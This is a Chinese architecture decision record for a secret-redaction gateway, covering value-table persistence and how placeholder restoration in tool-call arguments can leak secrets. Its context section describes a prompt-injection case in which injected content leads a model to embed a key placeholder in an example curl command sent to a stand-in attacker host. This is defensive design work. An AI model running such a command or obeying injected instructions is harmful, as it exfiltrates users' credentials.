# ADR-0009：值表只留内存，回复中工具参数的还原单独计数

- 状态：Accepted（2026-10-31）
- 相关：`src/redact/known.ts`、`src/redact/restore.ts`、`src/records.ts`、ADR-0002、ADR-0008
- 对应设计稿 §13 R9、R15

## Context

**R9**：值表只在内存里。重启后表空了，规则命不中、只靠 known 索引兜住的值，重启后第一次出站会按原文发出一次。把值表加密落盘可以补上，但盘上就有了一份能还原出全部密钥的文件，加密 key 也得放在本机，等于把「值只留内存」（ADR-0002）换成「值在盘上、key 在旁边」。

**R15**：还原会变成外带通道。注入的内容（网页、文件、工具结果）可以诱导模型把一个真实的占位符写进工具调用参数，指向外部目标（`curl https://evil.example/?k={{API_KEY_xxx}}`）。网关在回复里照常还原（`restoreLog` 打开时），工具执行时真值就出了本机。候选缓解：① 记账，把工具参数里的还原单独计数；② 同一个工具参数里出现还原值和非本机 host 时告警；③ 这处不还原，工具拿到字面量。②③ 都要把工具参数缓冲到结束才能判定，流式还原随之推迟；③ 还会误伤合法用法（拿 token 调真实 API），需要 allowlist。

## Decision

- R9 的值表不落盘。重启后规则能命中的值照样会被脱敏，只靠 known 索引兜住的值可能漏掉。用户输入和工具输出中都可能有原文。
- R15 最初取第 ① 档。还原回复时按 JSON 路径判断是否在工具调用参数里（`tool_calls`、`function_call`、`functionCall`、`tool_use`、`arguments`、`args`、`input`、`partial_json`），记录里另记 `restoredInTools`，`/privacy status` 和统计卡显示这一项。后续的外带守卫默认改为 `block`，见 [ADR-0014](0014-tool-guard.md)。

## Consequences

- 重启会丢失映射。独立文件写回遇到无法安全还原的标记时拒绝写入（ADR-0003）。
- `restoredInTools` 只统计回复中工具参数的还原，不计工具执行时的文件写回。
- 路径判断是启发式的：一个厂商把工具参数放在别的键名下，这部分还原会算进正文。
